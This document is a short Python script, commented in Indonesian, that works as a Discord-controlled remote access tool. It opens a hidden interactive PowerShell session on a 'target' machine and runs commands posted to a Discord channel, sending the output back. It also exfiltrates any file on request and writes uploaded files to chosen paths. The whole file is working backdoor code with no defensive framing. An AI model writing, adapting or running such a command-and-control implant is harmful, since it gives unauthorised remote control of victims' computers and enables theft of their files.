import discord
import asyncio
import subprocess
import base64
import os

TOKEN = ""
CHANNEL_ID = 1412054201453777041  # ganti dengan channel tujuan

intents = discord.Intents.default()
client = discord.Client(intents=intents)

# Jalankan PowerShell interaktif
proc = subprocess.Popen(
    ["powershell.exe"],
    stdin=subprocess.PIPE,
    stdout=subprocess.PIPE,
    stderr=subprocess.PIPE,
    text=True,
    shell=True
)

async def send_output(output):
    channel = client.get_channel(CHANNEL_ID)
    if len(output) < 1900:  # biar ga kena limit 2000 char
        await channel.send(f"```\n{output}\n```")
    else:
        with open("output.txt", "w", encoding="utf-8") as f:
            f.write(output)
        await channel.send(file=discord.File("output.txt"))
        os.remove("output.txt")

@client.event
async def on_ready():
    print(f"Logged in as {client.user}")

@client.event
async def on_message(message):
    if message.author == client.user:
        return

    content = message.content

    # Eksekusi command
    if content.startswith("!cmd "):
        command = content[5:] + "\n"
        proc.stdin.write(command)
        proc.stdin.flush()
        await asyncio.sleep(1)
        output = proc.stdout.read()
        await send_output(output)

    # Download file dari target
    elif content.startswith("!download "):
        filepath = content[10:].strip('"')
        if os.path.exists(filepath):
            await message.channel.send(file=discord.File(filepath))
        else:
            await message.channel.send("File tidak ditemukan.")

    # Upload file ke target
    elif content.startswith("!upload "):
        if message.attachments:
            save_path = content[8:].strip('"')  # lokasi target simpan
            attachment = message.attachments[0]
            await attachment.save(save_path)
            await message.channel.send(f"File disimpan ke {save_path}")
        else:
            await message.channel.send("Harap sertakan file.")

client.run(TOKEN)
